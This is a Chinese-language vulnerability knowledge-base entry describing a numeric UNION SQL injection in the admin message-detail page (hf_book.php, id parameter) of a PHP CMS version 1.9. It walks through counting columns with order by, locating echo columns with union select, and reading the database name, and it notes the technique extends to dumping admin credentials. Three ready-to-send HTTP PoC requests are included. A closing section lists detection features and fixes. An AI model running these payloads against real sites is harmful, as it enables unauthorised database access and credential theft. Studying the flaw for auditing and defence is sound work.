---
id: web-generic-sqli-book-id-numeric-union-echo
title: 后台留言详情 id 参数直接拼接数字型 UNION 注入：order by 猜列数后回显位读库
type: scenario
domain: web
path: web/generic/sqli
technique: numeric-get-id-union-echo-columns
tags:
- php
- cms
- sqli
- union-select
- numeric-injection
- code-audit
cve: []
severity: high
confidence: high
affected_versions: v1.9（原文审计对象版本；未给出修复版本与影响区间）
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1197
  verified_at: '2026-12-13T23:41:35+08:00'
  notes: 已对照原文与图片01-04核对，order by 11和12判列、union回显位第3和第5列、database()回显均与原文一致
url: /docs/web/generic/sqli/web-generic-sqli-book-id-numeric-union-echo/
draft: false
kb_aliases:
- hf_book.php 注入
- 留言详情 id 注入
- 数字型 UNION 注入
- order by 猜列数
- GET id 直接拼接
---

## 一句话结论

后台留言详情页把 `$_GET['id']` 不加引号、不做类型转换直接拼进 `select * from xycms_book where id=$sxid`，构成数字型注入；先用 `order by 11`/`order by 12` 判定查询为 11 列，再用 `and 1=2 union select 1,2,3,...,11#` 定位回显位（第 3、5 列），在第 3 列放入 `database()` 即可在页面读出库名。

## 原理

- **拼接点**：`/system/hf_book.php` 中 `$sxid=$_GET["id"];` 后直接 `$db->get_one("select * from xycms_book where id=$sxid", MYSQL_ASSOC)`；`$sxid` 未 intval、未加引号，`id` 处于数字上下文，无需闭合引号。
- **列数判定**：`id=11 order by 11#` 正常、`id=11 order by 12#` 报错，说明原查询共 11 列；`#` 注释掉代码尾部可能的附加条件。
- **回显位**：`id=11 and 1=2 union select 1,2,3,4,5,6,7,8,9,10,11#` 使原查询无结果、仅返回 union 行，页面“留言标题”“留言内容”位置分别显示 3 和 5，确认第 3、5 列为回显位。
- **取数**：把 `database()` 放到回显列即 `id=11 and 1=2 union select 1,2,database(),4,5,6,7,8,9,10,11#`，页面直接显示库名；同理可换 `user()`、`version()` 或 information_schema 子查询拖库。
- **为什么成立**：数字型参数被当作“天然安全”，开发者只想到它应是数字却未强制转换；查询结果又被模板回显，union 注入一步到位。

## 触发条件

- 目标为存在同款 id 直拼查询的版本（原文审计对象 v1.9），页面为后台留言详情（需管理员会话；同类前台页面则无需认证）。
- MySQL 数据库，支持 `union select` 与 `#` 注释。
- 查询结果有页面回显位（原文第 3、5 列）。

## 利用步骤

1. 以管理员会话访问 `/system/hf_book.php?id=11`，确认页面正常显示留言详情。
2. `id=11 order by 11#` 正常、`id=11 order by 12#` 报错，确定 11 列。
3. `id=11 and 1=2 union select 1,2,3,4,5,6,7,8,9,10,11#`，观察页面哪些位置显示数字，得到回显列 3、5。
4. `id=11 and 1=2 union select 1,2,database(),4,5,6,7,8,9,10,11#` 读库名，继续换子查询读取表名与管理员凭据。

## PoC

```http
GET /system/hf_book.php?id=11%20order%20by%2011%23 HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>
```

```http
GET /system/hf_book.php?id=11%20and%201=2%20union%20select%201,2,3,4,5,6,7,8,9,10,11%23 HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>
```

```http
GET /system/hf_book.php?id=11%20and%201=2%20union%20select%201,2,database(),4,5,6,7,8,9,10,11%23 HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>
```

## 变体与关联

- 变体：回显列被过滤时可改用报错注入（`extractvalue`）或时间盲注；`id` 被 intval 后失效。
- 关联：[[web-generic-sqli-numeric-order-sn-union-into-dumpfile]]（数字型拼接 + order by/union 的同类手法，后续转为 INTO DUMPFILE 写马）；[[web-generic-sqli-mysql-union-syntax-mutation-bypass]]（union 语法变形）；[[web-generic-sqli-bluecms-adjs-ad-id-union-injection]]（同为 CMS 数字 id union 注入的具体案例）。
- 边界：页面无回显、`id` 强制转换/参数化、WAF 拦截 `union`/`order by` 时失效。

## 检测与防御

- 检测：`id` 参数出现 `order by`、`union select`、`#`、`and 1=2` 等特征；同一会话对同一接口快速枚举列数与回显位；数据库错误日志中出现 union 语法错误。
- 防御：`$sxid = intval($_GET['id'])` 或参数化查询；后台接口做权限与 CSRF 校验；生产关闭详细错误回显；WAF 覆盖 `union select` 与 `order by` 组合特征。
